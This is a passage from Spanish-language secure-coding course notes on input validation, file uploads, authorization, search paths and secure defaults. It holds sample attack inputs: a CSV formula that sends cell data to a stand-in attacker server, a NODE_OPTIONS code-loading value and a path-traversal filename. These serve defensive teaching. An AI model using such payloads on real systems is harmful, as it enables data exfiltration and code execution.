=IMPORTXML(CONCAT("http://servidor-del-atacante?v=", CONCATENATE(A2:E2)), "//a")
```

Los valores especialmente problemáticos son los que empiezan por **`=`**, **`+`**, **`-`** y **`@`** (y también por tabulador o retorno de carro).

### Cómo protegerse

Al **leer** CSV de una fuente no confiable:

1. Asegúrate de que **cada celda** cumple el **formato esperado** para su columna.
2. **No pases** datos que no superen la validación.
3. Ten especial cuidado con las celdas que empiezan por `=`, e **intenta no pasarlas** a otros sistemas, porque algunas herramientas ejecutarían su contenido.

> La solución, como siempre: **validar cada campo antes de aceptarlo**.

#### Valida por tipo, no solo por el primer carácter

| Valor | ¿Empieza por carácter peligroso? | ¿Es legítimo? |
| --- | --- | --- |
| `=IMPORTXML(...)` | Sí | ❌ Nunca en un campo de datos |
| `+57 300 123 4567` | Sí | ✅ En una columna de **teléfono** |
| `-5` | Sí | ✅ En una columna **numérica** |
| `@SUM(A1)` | Sí | ❌ |
| `Santiago` | No | ✅ En una columna de **nombre** |

Por eso, lo correcto es validar **cada columna con su allowlist** (el teléfono con un patrón de teléfono, el número como número) y no solo mirar el primer carácter.

```js
// Lectura: cada columna con su propia validación
const columnas = {
  nombre:   (v) => /^[\p{L} '-]{1,100}$/u.test(v),
  telefono: (v) => /^\+?[0-9 ]{7,20}$/.test(v),
  monto:    (v) => /^-?(0|[1-9][0-9]{0,11})(\.[0-9]{1,2})?$/.test(v),
};
const filaValida = (fila) => Object.entries(columnas).every(([col, ok]) => typeof fila[col] === 'string' && ok(fila[col]));
```

#### Y al exportar CSV

Si **tu aplicación genera** un CSV que alguien abrirá en Excel (un reporte, una exportación de datos), los valores que vinieron de usuarios pueden llevar fórmulas. La recomendación de OWASP es **neutralizarlas** anteponiendo una comilla simple y entrecomillando el campo (probado):

```js
const PELIGROSOS = /^[=+\-@\t\r]/;

function celdaCsv(valor) {
  let s = String(valor ?? '');
  if (PELIGROSOS.test(s)) s = `'${s}`;              // Excel la muestra como texto, no la ejecuta
  return `"${s.replace(/"/g, '""')}"`;              // entrecomillar y escapar comillas
}

celdaCsv('=1+1');          // "'=1+1"
celdaCsv('Santiago');      // "Santiago"
celdaCsv('con "comillas"');// "con ""comillas"""
```

> 🗒️ Esta vulnerabilidad está catalogada como **CWE-1236** (*Improper Neutralization of Formula Elements in a CSV File*).

## Validar subidas de archivos

A veces los programas necesitan aceptar **archivos subidos** de tipos especiales (por ejemplo, imágenes). Si tu programa lo permite:

1. **Limita** las subidas a **tipos de archivo concretos**.
2. Verifica que cada archivo **sea realmente** del tipo esperado según:
   - su **tipo MIME**, y
   - su **contenido**, **no solo la extensión** del nombre.

### Restricciones en el nombre del archivo

- **Limita qué caracteres** se permiten. Los **alfanuméricos** suelen ser seguros; cualquier otro, sobre todo **`/` y `\`**, puede dar problemas (por ejemplo, *path traversal* con `../../`). Permite solo los que **sepas con certeza** que son seguros.
- Cuando sea posible, define una **allowlist de extensiones aprobadas** y acepta solo esas.

### Por qué el contenido importa más que la extensión

El nombre y el MIME (`Content-Type`) **los manda el cliente**: el atacante puede poner `foto.png` y `image/png` a un script PHP. El **contenido**, en cambio, revela el tipo real: casi todos los formatos empiezan por unos bytes fijos, llamados **bytes mágicos** (*magic bytes*).

| Tipo | Bytes mágicos al inicio |
| --- | --- |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| JPEG | `FF D8 FF` |
| PDF | `25 50 44 46 2D` (`%PDF-`) |

```js
// Validación de una subida: nombre, tamaño, contenido real, MIME y extensión deben coincidir (probado)
const FIRMAS = {
  'image/png':       { ext: ['png'],        bytes: [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A] },
  'image/jpeg':      { ext: ['jpg', 'jpeg'], bytes: [0xFF, 0xD8, 0xFF] },
  'application/pdf': { ext: ['pdf'],        bytes: [0x25, 0x50, 0x44, 0x46, 0x2D] },
};

const tipoReal = (buf) =>
  Object.keys(FIRMAS).find((mime) => FIRMAS[mime].bytes.every((b, i) => buf[i] === b)) ?? null;

function validarArchivo({ nombreOriginal, mimeDeclarado, buffer }, { maxBytes = 5 * 1024 * 1024 } = {}) {
  if (buffer.length === 0 || buffer.length > maxBytes) return 'tamaño no permitido';
  const m = /^[A-Za-z0-9_-]{1,100}\.([a-z0-9]{1,5})$/.exec(nombreOriginal.toLowerCase());
  if (!m) return 'nombre no permitido';
  const real = tipoReal(buffer);
  if (!real) return 'tipo de contenido no permitido';
  if (real !== mimeDeclarado) return 'el MIME declarado no coincide con el contenido';
  if (!FIRMAS[real].ext.includes(m[1])) return 'la extensión no coincide con el contenido';
  return 'OK';
}
```

| Archivo subido | MIME declarado | Resultado |
| --- | --- | --- |
| `foto.png` (PNG real) | `image/png` | ✅ OK |
| `contrato.pdf` (PDF real) | `application/pdf` | ✅ OK |
| `foto.png` (en realidad, código PHP) | `image/png` | ❌ tipo de contenido no permitido |
| `foto.jpg` (en realidad, PNG) | `image/jpeg` | ❌ el MIME no coincide con el contenido |
| `../../etc/passwd.png` | `image/png` | ❌ nombre no permitido |
| `foto.png.exe` | `image/png` | ❌ nombre no permitido (doble extensión) |
| archivo vacío | `image/png` | ❌ tamaño no permitido |

### Buenas prácticas adicionales

| Práctica | Por qué |
| --- | --- |
| **Genera tú el nombre** con el que se guarda (`crypto.randomUUID() + '.png'`) | El nombre original es entrada no confiable; guárdalo aparte solo como dato |
| **Guarda fuera de la carpeta pública** del servidor web (o en Azure Blob Storage) | Que un archivo subido nunca pueda **ejecutarse** en el servidor |
| Al servirlo, fija `Content-Type` y añade `Content-Disposition: attachment` y `X-Content-Type-Options: nosniff` | Que el navegador no lo interprete como HTML o script |
| **Limita el tamaño** en la propia librería de subida (por ejemplo, `limits.fileSize` en `multer`) | Que no consuman memoria ni disco sin control |

> Comprobar los bytes mágicos no es infalible: existen archivos **políglotas** (válidos como dos formatos a la vez). Por eso se combina con las prácticas anteriores: aunque se cuele algo raro, **no se ejecuta**.

> 🗒️ **Nota del curso:** las subidas sin restricción son tan comunes que fueron el **n.º 16 del CWE Top 25 de 2019**: [**CWE-434**](https://cwe.mitre.org/data/definitions/434.html) (*Unrestricted Upload of File with Dangerous Type*).

## Reducir la superficie de ataque y autorizar cada petición

En el capítulo de diseño (Parte 1) se vio la importancia de **reducir la superficie de ataque**: las interfaces a las que puede llegar un atacante. Ojo con lo que significa:

| ❌ No significa | ✅ Significa |
| --- | --- |
| "Limitar las interfaces que **pretendes** que usen los usuarios" | Diseñar la implementación para que el atacante **no pueda acceder** a la mayoría de las interfaces, y **proteger con cuidado** las que sí son accesibles |

Aun con una superficie reducida, el atacante seguirá intentando peticiones. Hay que asegurarse de que **cada petición esté autorizada** antes de atenderla. La **autorización** decide si una petición está **permitida para ese usuario o programa**.

### Comprobaciones de autorización: consistentes y tempranas

| Regla | En la práctica |
| --- | --- |
| **Que no se puedan saltar** | Aplicarlas por defecto a todo el router, no ruta por ruta (mediación completa, [nota 11](../11-diseno-seguro/README.md)) |
| **En arquitecturas tipo MVC**, en la entrada del **controlador** y/o en la capa del **modelo** | Middleware o *guard* al entrar, **y** consultas que filtran por dueño en el modelo |
| **Guardar los datos de forma que solo las peticiones autorizadas puedan tener éxito** | Que la propia consulta incluya al dueño: aunque se olvide un `if`, no devuelve datos ajenos |
| **Que un humano pueda ver fácilmente** que cada petición se autoriza | Comprobarlo **lo antes posible** en el flujo: es más rápido de revisar y es más probable que esté bien |

```js
// Express: autorización temprana (controlador) + datos que solo devuelven lo autorizado (modelo)
const router = express.Router();
router.use(authenticate);                          // ¿quién eres?

router.get('/polizas/:id',
  requierePermiso('polizas:leer'),                 // ¿puedes hacer esto? (controlador)
  async (req, res) => {
    const poliza = await Poliza.findOne({
      _id: req.params.id,
      tomadorId: req.user.id,                      // (modelo) solo si es tuya
    });
    if (!poliza) return res.sendStatus(404);
    res.json(poliza);
  });
```

```ts
// NestJS: el mismo patrón con un guard global (se aplica a todo por defecto)
app.useGlobalGuards(new AuthGuard(), new PermisosGuard(reflector));

@Get(':id')
@Permisos('polizas:leer')
obtener(@Param('id') id: string, @Usuario() user: UsuarioActual) {
  return this.polizas.buscarDelTomador(id, user.id);   // el repositorio filtra por dueño
}
```

> Esta es la vulnerabilidad que explotaste en el **lab SecureBank** (IDOR): el servidor devolvía la cuenta por su `id` **sin comprobar** que fuera del usuario de la sesión.

> 🗒️ **Nota del curso:** la autorización inadecuada es tan común que *Broken Access Control* fue el **n.º 5 del OWASP Top 10 de 2017** y el **n.º 1 en 2021** (y sigue siendo **A01:2025**). En el CWE Top 25: **autorización incorrecta**, [CWE-863](https://cwe.mitre.org/data/definitions/863.html) (n.º 38 en 2021, n.º 33 en 2019), y **autorización ausente**, [CWE-862](https://cwe.mitre.org/data/definitions/862.html) (n.º 18 en 2021, n.º 34 en 2019).

## Identificación y autenticación (I&A)

Para autorizar algo, antes tiene que haber **identificación y autenticación**: asegurarse de que la petición viene de quien dice ser.

| Recomendación | Detalle |
| --- | --- |
| **Usa servicios, librerías o frameworks reconocidos** | No construyas tu propia autenticación si puedes evitarlo (Entra ID, Auth0, Keycloak, Passport…) y revisa con cuidado cómo manejas los datos de identidad |
| **Valida la identidad antes de hacer nada con ella** | El usuario o el email también son entrada no confiable: valídalos primero para reducir los ataques al proceso de login |
| **Mensaje genérico al fallar** | Responde solo **"login fallido"** (o similar) cuando falle la combinación de identidad y contraseña. **No digas si el usuario existe**: así el atacante no puede confirmar qué cuentas son válidas |
| **Soporta MFA** | Directamente o mediante un servicio: es más fuerte que solo contraseña |

### Login que no revela si el usuario existe (probado)

El mensaje genérico no basta si el **tiempo de respuesta** delata la diferencia: comprobar una contraseña con un hash lento tarda decenas de milisegundos, mientras que buscar un usuario que no existe tarda casi cero. Por eso se calcula **siempre** un hash, aunque el usuario no exista:

```js
// HASH_FICTICIO se calcula una vez al arrancar, con el mismo algoritmo que las contraseñas reales
async function login(email, password) {
  const usuario = await Usuario.findOne({ email });
  const ok = await verificarPassword(password, usuario?.hash ?? HASH_FICTICIO);
  if (!usuario || !ok) throw new Error('Usuario o contraseña incorrectos');   // mismo mensaje siempre
  return usuario;
}
```

| Intento | Mensaje | Tiempo |
| --- | --- | --- |
| Usuario existe, contraseña correcta | OK | ~52 ms |
| Usuario existe, contraseña incorrecta | Usuario o contraseña incorrectos | ~50 ms |
| Usuario **no existe** | Usuario o contraseña incorrectos | ~39 ms (sin el hash ficticio: **~0,003 ms**) |

### Buenas prácticas con contraseñas

| Práctica | Por qué | Cómo |
| --- | --- | --- |
| **No mostrar más de 1 carácter** de la contraseña a la vez | Que nadie la vea por encima del hombro (*shoulder surfing*) | `<input type="password">` |
| **Permitir gestores de contraseñas** al iniciar sesión, crearla o cambiarla | Obligar a escribirla a mano empuja a usar contraseñas malas y desanima el uso de gestores (considerado una buena práctica) | **No bloquear pegar** en el campo; usar `autocomplete="current-password"` y `"new-password"` |
| **Pedir la contraseña actual** al cambiarla | Si el atacante controla la cuenta un momento, no puede cambiar la contraseña fácilmente | Campo obligatorio en el formulario y comprobado en el servidor |
| **Pedir la nueva contraseña dos veces** y comprobar que coinciden | Que se use la contraseña que el usuario quería, y que el gestor la envía de forma consistente | Comparar ambos campos |
| **Avisar al usuario** cuando cambia una credencial (contraseña, tokens MFA) | Si no fue él, se entera **de inmediato** | Email o SMS |

```html
<!-- Login -->
<input type="email"    name="email"    autocomplete="username" required>
<input type="password" name="password" autocomplete="current-password" required>

<!-- Cambio de contraseña: actual + nueva dos veces, y sin bloquear "pegar" -->
<input type="password" name="actual"    autocomplete="current-password" required>
<input type="password" name="nueva"     autocomplete="new-password" required>
<input type="password" name="confirmar" autocomplete="new-password" required>
```

> 🗒️ **Nota del curso:** *Identification and Authentication Failures* fue el **n.º 7 del OWASP Top 10 de 2021** (en 2025, **A07:2025 Authentication Failures**). *Broken Authentication* fue el **n.º 2 en 2017**. En el CWE Top 25: **autenticación incorrecta**, [CWE-287](https://cwe.mitre.org/data/definitions/287.html) (n.º 13 en 2019, n.º 14 en 2021), y **falta de autenticación en una función crítica**, [CWE-306](https://cwe.mitre.org/data/definitions/306.html) (n.º 11 en 2021, n.º 36 en 2019).

### Verificar la autenticación y la autorización

Las herramientas de verificación (Parte 3 del curso) encuentran algunos problemas, pero suelen ser **menos eficaces con la autenticación y la autorización**, porque no tienen suficiente información para saber **qué es aceptable y qué no**.

Ayuda tener **tests que comprueben que las peticiones no autorizadas se rechazan**, pero lo más fiable es asegurarse de que:

1. **Cada camino de entrada** está autenticado y autorizado donde corresponde.
2. La implementación es **consistente y fácil de revisar**, para que un revisor humano confirme rápido que **no falta ninguna**.

```js
// Jest + Supertest: TODAS las rutas protegidas rechazan peticiones sin token o con el token de otro usuario
const rutasProtegidas = [
  ['get',    '/polizas'],
  ['get',    '/polizas/123'],
  ['post',   '/cotizaciones'],
  ['delete', '/polizas/123'],
];

describe.each(rutasProtegidas)('%s %s', (metodo, ruta) => {
  test('sin token → 401', async () => {
    const res = await request(app)[metodo](ruta);
    expect(res.status).toBe(401);
  });
});

test('un usuario no puede ver la póliza de otro → 404', async () => {
  const res = await request(app)
    .get(`/polizas/${polizaDeBob.id}`)
    .set('Authorization', `Bearer ${tokenDeAlice}`);
  expect(res.status).toBe(404);
});
```

> Mantén la lista de rutas **junto a la definición del router** (o genérala a partir de él): así, una ruta nueva sin protección hace **fallar** el test.

### Historia real: Target (2013)

| | |
| --- | --- |
| **Qué pasó** | La red de la empresa Target fue vulnerada |
| **Qué se robó** | **40 millones** de números de tarjetas de crédito y débito, y **70 millones** de registros de datos personales |
| **Costo** | Difícil de calcular; solo las cooperativas de crédito gastaron **más de 200 millones de dólares** en reemitir tarjetas |
| **Cómo entraron** | Probablemente por un **proveedor externo de climatización** (HVAC): los atacantes usaron **sus credenciales comprometidas** para entrar en la red de Target |
| **Por qué llegaron tan lejos** | La **segmentación** entre las redes no sensibles y las sensibles dentro de Target era **débil** |

Fuente: [*Breaking the Target: An Analysis of Target Data Breach and Lessons Learned*](https://arxiv.org/pdf/1701.04940), de Xiaokui Shu, Andrew Ciambrone y Danfeng Yao (2017).

> **Lecciones:** las credenciales de un tercero solo deberían dar acceso a **lo mínimo** (mínimo privilegio), y las redes sensibles deben estar **separadas** de las demás (mínimo mecanismo común). Autenticar al proveedor no basta: también hay que **autorizar** y **limitar** a qué puede llegar.

## Rutas de búsqueda (*search paths*)

Las aplicaciones a menudo tienen que **buscar otros recursos**: librerías, comandos, paquetes… Esa búsqueda suele estar controlada por una **ruta de búsqueda**: una ubicación o lista de ubicaciones donde buscar.

| Ejemplo | Qué busca |
| --- | --- |
| `PATH` | Directorios de **ejecutables**, en sistemas tipo Unix y en Windows |
| `PYTHONPATH`, `NODE_PATH` y otras variables "tipo PATH" | Módulos del lenguaje |
| Configuración de los gestores de paquetes | Repositorios o registros de paquetes (ver la confusión de dependencias en la [nota 12](../12-reutilizacion-de-software/README.md)) |

**Si un atacante controla la ruta de búsqueda**, puede hacer que la aplicación **ejecute código malicioso**, use datos controlados por él o revele datos privados. Por ejemplo, controlando `PATH` puede hacer que la aplicación ejecute **programas que no debería**.

> La mejor solución: que el atacante **no pueda controlar** la ruta de búsqueda, ya sea impidiéndolo por completo o **fijándola a un valor seguro y conocido** antes de usarla.

### El directorio actual en la ruta

Un problema relacionado: que la ruta incluya un lugar que el atacante pueda **controlar o influir** de forma inesperada.

- Si `PATH` incluye el **directorio actual** (`.` o una **entrada vacía**) **antes** de los directorios de confianza, el directorio actual se busca **primero**.
- ⚠️ Un atacante podría poner ahí un archivo malicioso (por ejemplo, un `ls` o un `node` falso) y tu aplicación **ejecutaría su código** en vez del programa de confianza.
- Los sistemas tipo Unix antiguos tenían este `PATH` inseguro **por defecto**.

### El error de concatenación

Hoy pasa a menudo al **agregar un directorio** concatenando el separador y el nuevo directorio: si la ruta **estaba vacía**, se añade una **entrada vacía al principio**.

| Código | Resultado | Problema |
| --- | --- | --- |
| `'' + ':' + '/usr/share/foo'` | `":/usr/share/foo"` | Entrada vacía al principio → se busca **primero el directorio actual** |
| `undefined + ':' + '/usr/share/foo'` (variante de **JavaScript**) | `"undefined:/usr/share/foo"` | Añade un directorio **relativo** llamado `undefined`, que se busca desde el directorio actual |

La solución: **solo insertar el separador si ya hay texto** (probado):

```js
const path = require('node:path');

const agregarARuta = (actual, dir) => (actual ? actual + path.delimiter + dir : dir);

agregarARuta('', '/usr/share/foo');          // '/usr/share/foo'
agregarARuta(undefined, '/usr/share/foo');   // '/usr/share/foo'
agregarARuta('/a', '/b');                    // '/a:/b'
```

### Contramedidas

| Contramedida | Detalle |
| --- | --- |
| **Revisar las rutas de búsqueda al arrancar** | Busca entradas inseguras (vacías o `.`) **antes** de las de confianza, como `/usr/bin`. En **Windows**, comprueba que el **modo seguro de búsqueda de DLL** (*safe DLL search mode*) esté activado. Puedes **detener** la aplicación o al menos **avisar** si la configuración es insegura |
| **Usar rutas completas** al ejecutar programas, importar librerías o pedir paquetes | La aplicación llama directamente al recurso que quiere, sin depender de la ruta de búsqueda. Es un **hardening fuerte**, aunque puede dificultar la **portabilidad** entre sistemas |

```js
// Al arrancar: detectar entradas inseguras en PATH (probado)
const path = require('node:path');

function entradasInseguras(valor) {
  return (valor ?? '')
    .split(path.delimiter)
    .filter((dir) => dir === '' || dir === '.' || !path.isAbsolute(dir));
}

const malas = entradasInseguras(process.env.PATH);
if (malas.length > 0) {
  console.error('PATH inseguro, contiene entradas relativas o vacías:', malas);
  process.exit(1);   // o al menos registrar un aviso
}

// Al ejecutar un programa: ruta completa y sin shell
const { execFile } = require('node:child_process');
execFile('/usr/bin/convert', ['entrada.png', 'salida.jpg']);   // no depende de PATH
```

| `PATH` | Entradas inseguras detectadas |
| --- | --- |
| `/usr/local/bin:/usr/bin:/bin` | ninguna |
| `:/usr/bin` | la entrada vacía (posición 0) |
| `.:/usr/bin` | `.` |
| `/usr/bin::/bin` | la entrada vacía del medio |
| `/usr/bin:./node_modules/.bin` | `./node_modules/.bin` (relativa) |

> Estas prácticas **limitan dónde busca** tu aplicación sus dependencias y reducen el riesgo de cargar código malicioso.

### Variables de entorno en programas privilegiados

Muchos valores de configuración, incluidas las rutas de búsqueda, llegan por **variables de entorno**.

- Algunos entornos, como el **JavaScript del navegador**, no tienen variables de entorno.
- En casi todos los demás (cliente y servidor) existen y **suelen considerarse confiables**: solo las fija quien tiene autorización para hacerlo.

**El caso especial: programas `setuid` y `setgid`.** Los sistemas tipo Unix (Linux, macOS) permiten ejecutar programas con **privilegios elevados**:

| Tipo | Se ejecuta con los privilegios de… |
| --- | --- |
| **setuid** | Su **dueño**, no de quien lo ejecuta |
| **setgid** | Su **grupo**, no de los grupos de quien lo ejecuta |

Estos programas **heredan muchas entradas de fuentes potencialmente no confiables**: el directorio actual y las **variables de entorno**, que en este caso **puede fijarlas el atacante**.

> 💡 Muchas veces lo más seguro es **no escribir programas setuid/setgid**: los sistemas modernos rara vez los necesitan.

Las variables de entorno son especialmente traicioneras: hay muchos enfoques inseguros **que parecen seguros**, y como normalmente se confía en ellas, muchos desarrolladores no están preparados para el caso en que vienen de una fuente no confiable.

#### Si tienes que escribir un programa setuid/setgid

Debe **protegerse de todas las entradas peligrosas**, incluidos el directorio actual y las variables de entorno:

1. **Extrae solo** las variables que el programa necesita de verdad.
2. **Valida** esos valores con cuidado.
3. **Borra todas las demás** y fija solo las conocidas y seguras (incluidos los valores seguros que se den al arrancar).

Borrar todas las variables suele ser fácil: poner la variable global **`environ`** a un puntero nulo o su equivalente (está definida en [POSIX](https://pubs.opengroup.org/onlinepubs/9699919799/functions/environ.html)). Hazlo **al principio, antes de crear hilos**.

> **No basta con quitar unas cuantas variables**: el atacante puede crear una estructura de variables extraña, y hay **demasiadas variables peligrosas** (como `LD_LIBRARY_PATH`) como para intentar quitarlas una a una. Es otro caso de **allowlist en vez de denylist**: solo las pocas variables que necesitas, con sus valores permitidos, y nada más. **Incluido `PATH`.**

#### El mismo principio en Node.js: procesos hijos

Node.js casi nunca se usa para programas setuid, pero el principio aplica cada vez que tu aplicación **lanza un proceso hijo**: por defecto, el hijo **hereda todas** las variables de entorno. Y Node tiene su propia variable peligrosa, equivalente a `LD_LIBRARY_PATH`: **`NODE_OPTIONS`**, que puede **cargar código** en cualquier proceso `node`.

```js
const { execFile } = require('node:child_process');

// ❌ Hereda todo el entorno: si alguien controla NODE_OPTIONS (por ejemplo, '--require /tmp/evil.js'),
//    su código se ejecuta dentro del proceso hijo
execFile(process.execPath, ['tarea.js']);

// ✅ Allowlist: el hijo solo recibe las variables necesarias, con valores seguros
execFile(process.execPath, ['tarea.js'], {
  env: { PATH: '/usr/bin:/bin', LANG: 'C.UTF-8' },
});
```

| Prueba | Resultado |
| --- | --- |
| Hijo heredando `process.env` con `NODE_OPTIONS='--require /tmp/evil.js'` | ❌ Se ejecutó el código del atacante **antes** del programa legítimo (en el sandbox de prueba, **como root**) |
| Hijo con `env` en allowlist | ✅ Solo recibió `PATH` y `LANG`; el código del atacante **no** se ejecutó |

> 🗒️ **Nota del curso:** la ruta de búsqueda no confiable es tan común que fue el **n.º 22 del CWE Top 25 de 2019**: [**CWE-426**](https://cwe.mitre.org/data/definitions/426.html) (*Untrusted Search Path*). El n.º 34 cubre el relacionado **elemento de ruta de búsqueda no controlado**, [**CWE-427**](https://cwe.mitre.org/data/definitions/427.html).

## Valores por defecto seguros y arranque seguro

Hay un conjunto especial de entradas que se usan al arrancar: la **información de configuración**, que puede ser **crítica para la seguridad**.

Los sistemas modernos tienen muchos componentes, y tu software probablemente será **una pequeña parte** de algo mucho más grande. **No esperes que la gente lea con cuidado tu documentación: no lo hará.** En su lugar, **haz que sea fácil usar tu software de forma segura**.

### Configuración segura

| Práctica | Detalle |
| --- | --- |
| **Arranca de forma segura** | El software debe ser **seguro por defecto**. Si no hay configuración, haz lo seguro, normalmente **denegar el acceso** |
| **Ejemplos seguros** | La gente **copia y pega** los ejemplos. Las configuraciones y el código de ejemplo deben ser seguros. No crees ejemplos que **permitan acceso a todos**, salvo que ese sea de verdad el uso normal |
| **Comentarios claros** | Haz los ejemplos tan restrictivos como sea razonable, con **muchos comentarios claros** para que el administrador entienda qué hace cada parte |
| **Simplifica** | Si un ejemplo seguro es demasiado complicado de explicar, tu configuración o tu API son **demasiado complejas** o tienen **malos valores por defecto**. No arregles solo la documentación: **arregla el código** para que sea fácil de usar de forma segura |

```js
// ❌ Inseguro por defecto: sin configuración, todo abierto
const corsOrigin = process.env.CORS_ORIGIN || '*';
const adminPassword = process.env.ADMIN_PASSWORD || 'admin123';

// ✅ Seguro por defecto: sin configuración, nada abierto (o no arranca)
const corsOrigin = process.env.CORS_ORIGIN ?? false;          // false = CORS desactivado
const adminPassword = process.env.ADMIN_PASSWORD;             // obligatoria (ver comprobaciones abajo)
```

### De dónde sacar la configuración

**Obtén la configuración (sobre todo si puede contener código) de una fuente confiable**, no de un usuario no confiable.

| Tipo de aplicación | Fuente confiable | Cuidado con |
| --- | --- | --- |
| **Aplicación de escritorio** | El directorio del usuario o una carpeta de configuración dentro de él (`$HOME/.config`) | **El directorio actual**: el usuario pudo haber descomprimido ahí datos de un atacante |
| **Aplicación web en el servidor** | Solo configuración y código de **fuentes confiables** (sus directorios locales, Key Vault, secretos de Kubernetes) | Descargar configuración o código de sitios externos |
| **Aplicación web en el cliente** | Lo que permita la **CSP** (*Content Security Policy*) | Cargar recursos desde cualquier origen |

> ⚠️ Trata las fuentes de configuración como **superficie de ataque**: incluso archivos que parecen confiables pueden haber sido manipulados.

### Comprobar al arrancar que los supuestos de seguridad siguen siendo ciertos

Al arrancar, o incluso **periódicamente**, comprueba que tus **supuestos de seguridad siguen siendo válidos**, y **detente** si no lo son. Por ejemplo:

- Si accedes a **archivos privados**, que **no** sean legibles por el grupo ni por todos.
- Si es una aplicación web, que se use **HTTPS (TLS)**.

Algunas comprobaciones no valen la pena (son demasiado difíciles), pero **incluso unas pocas** pueden detectar y evitar problemas graves.

```js
// Comprobaciones de seguridad al arrancar (probado): si algo falla, la aplicación NO arranca
const fs = require('node:fs');

function comprobarArranque(config) {
  const errores = [];

  for (const clave of ['DATABASE_URL', 'JWT_SECRET']) {
    if (!config[clave]) errores.push(`Falta ${clave}`);
  }
  if (config.JWT_SECRET && config.JWT_SECRET.length < 32) errores.push('JWT_SECRET demasiado corto');

  if (config.TLS_KEY_PATH) {
    const modo = fs.statSync(config.TLS_KEY_PATH).mode & 0o777;
    if (modo & 0o077) errores.push(`${config.TLS_KEY_PATH} tiene permisos ${modo.toString(8)}: debe ser 600 o 400`);
  }

  if (config.NODE_ENV === 'production' && !String(config.PUBLIC_URL).startsWith('https://')) {
    errores.push('En producción PUBLIC_URL debe usar https://');
  }
  return errores;
}

const errores = comprobarArranque(process.env);
if (errores.length) {
  console.error('Configuración insegura, no se arranca:\n- ' + errores.join('\n- '));
  process.exit(1);
}
```

| Configuración | Resultado |
| --- | --- |
| Todo correcto | ✅ Arranca |
| Sin `JWT_SECRET` | ❌ Falta JWT_SECRET |
| `JWT_SECRET='admin123'` | ❌ Demasiado corto |
| Clave privada con permisos `644` | ❌ Debe ser 600 o 400 |
| `PUBLIC_URL` con `http://` en producción | ❌ Debe usar https |

> Incluso unas comprobaciones automáticas mínimas al arrancar pueden **revelar errores de configuración** o **evitar exposiciones inesperadas**.

### Cuando hay que desactivar una medida de seguridad

A veces los usuarios necesitan **desactivar alguna medida de seguridad**. Que sea un **caso excepcional**: normalmente no debería hacer falta. Y cuando haga falta, manéjalo con cuidado:

| Paso | Qué hacer |
| --- | --- |
| **Avisar al usuario** | Que sepa que está desactivando algo **importante** y cuáles son las **consecuencias** |
| **Documentarlo con claridad** | Como mínimo, que la documentación diga que es **peligroso** y **por qué** |
| **Registrarlo** | Informar o al menos **registrar al arrancar** qué medida está desactivada, que es peligroso y **cómo reactivarla** |

**Ejemplo real, del propio Node.js:** si desactivas la verificación de certificados TLS con `NODE_TLS_REJECT_UNAUTHORIZED=0`, Node **avisa** (comprobado):

```
Warning: Setting the NODE_TLS_REJECT_UNAUTHORIZED environment variable to '0' makes TLS connections
and HTTPS requests insecure by disabling certificate verification.
```

Lo mismo en tu propia aplicación:

```js
if (process.env.DESACTIVAR_RATE_LIMIT === 'true') {
  logger.warn(
    'SEGURIDAD: el rate limiting está DESACTIVADO. La API queda expuesta a fuerza bruta y DoS. ' +
    'Para reactivarlo, elimina DESACTIVAR_RATE_LIMIT.'
  );
} else {
  app.use(rateLimit({ windowMs: 60_000, max: 100 }));
}
```

### Confiar en la fuente de la configuración

La mayoría de los sistemas grandes necesitan un mecanismo para **recibir configuración**. Asegúrate de que **puedes confiar en la fuente**, si importa.

- Los programas **setuid** reciben variables de entorno de un posible adversario: deben validarlas, extraer las permitidas, **borrar todo** y fijar solo las confiables (ver la sección anterior).
- ⚠️ Los sistemas grandes suelen **pasar configuración entre componentes**. Si **un solo eslabón** de esa cadena no es confiable, **todo el sistema** puede estar en riesgo.

### Arranque seguro (*secure boot*) y control físico

Algunos sistemas dependen del **arranque seguro** (o mecanismos similares) para garantizar que solo se ejecute cierto software.

| Si el dispositivo lo controla físicamente… | Valoración del arranque seguro |
| --- | --- |
| **Un posible atacante** (por ejemplo, un smartphone) | **No te lo tomes demasiado en serio**: quien tiene el **control físico** tiene el **control total**. El arranque seguro se ha roto **una y otra vez**; suponer que nunca volverá a pasar ignora las lecciones del pasado |
| **Una parte de confianza** | Es **mucho más útil**: es una protección **adicional** para quien ya tiene el control físico |

> Mejor diseña el sistema para **no tener que confiar en la aplicación de ese dispositivo**: ejecuta el software en el que necesitas confiar **en hardware controlado por alguien de confianza** (tu servidor). Es la misma idea de la [nota 11](../11-diseno-seguro/README.md): *el código de confianza, en un entorno de confianza*.

> 🗒️ **Nota del curso:** la mala configuración de seguridad es tan común en aplicaciones web que fue el **n.º 6 del OWASP Top 10 de 2017** y el **n.º 5 en 2021** (en 2025 sube al **A02**). [**CWE-276**](https://cwe.mitre.org/data/definitions/276.html) (*Incorrect Default Permissions*) es el **n.º 19 del CWE Top 25 de 2021**.

## Mejorar la disponibilidad teniendo en cuenta las entradas

Como se vio antes, suele ser **difícil garantizar la disponibilidad** en todas las circunstancias. Por ejemplo, si un sistema es accesible desde Internet, un atacante puede lanzar un **DDoS** (*Distributed Denial of Service*) a gran escala que **agote los recursos** del servicio.

Pero si se trata la disponibilidad como un problema de **gestión de riesgos** ([nota 07](../07-gestion-de-riesgos/README.md)), la situación no es tan grave. El objetivo es **reducir el riesgo** de DoS, es decir, su **probabilidad** o su **impacto**. La probabilidad baja si el ataque es más **difícil**, más **arriesgado** o más **costoso en recursos** para el atacante.

> La disponibilidad consiste en **gestionar el riesgo**, no en eliminarlo: haz que los ataques sean **más difíciles, más arriesgados y más caros** para el atacante.

### Apalancamiento (*leverage*)

Un concepto útil para pensar en la disponibilidad es el **apalancamiento**. Según Jacob Kaplan-Moss ([*Not all attacks are equal*](https://jacobian.org/2020/sep/11/analyzing-dos-vulnerabilities/), 2020): una vulnerabilidad de DoS tiene **apalancamiento alto** si el atacante puede consumir **muchos recursos de tu servidor** con **muy pocos recursos propios**. A mayor apalancamiento, mayor riesgo y más motivos para **atacar el problema directamente**; con poco apalancamiento, es más razonable **aceptar el riesgo** o apoyarse en otras mitigaciones.

> Revisa cada tipo de entrada: **¿puede un atacante enviar muy poca entrada y consumir muchos recursos?** Esas entradas pequeñas y fáciles de amplificar son las de **mayor riesgo para la disponibilidad**.

| Recurso | Cómo se agota | Ejemplo | Mitigación en Node.js |
| --- | --- | --- | --- |
| **Ancho de banda** | Una entrada produce una salida **desproporcionadamente grande** | `GET /polizas?limit=1000000` | **Paginación** con un máximo fijo |
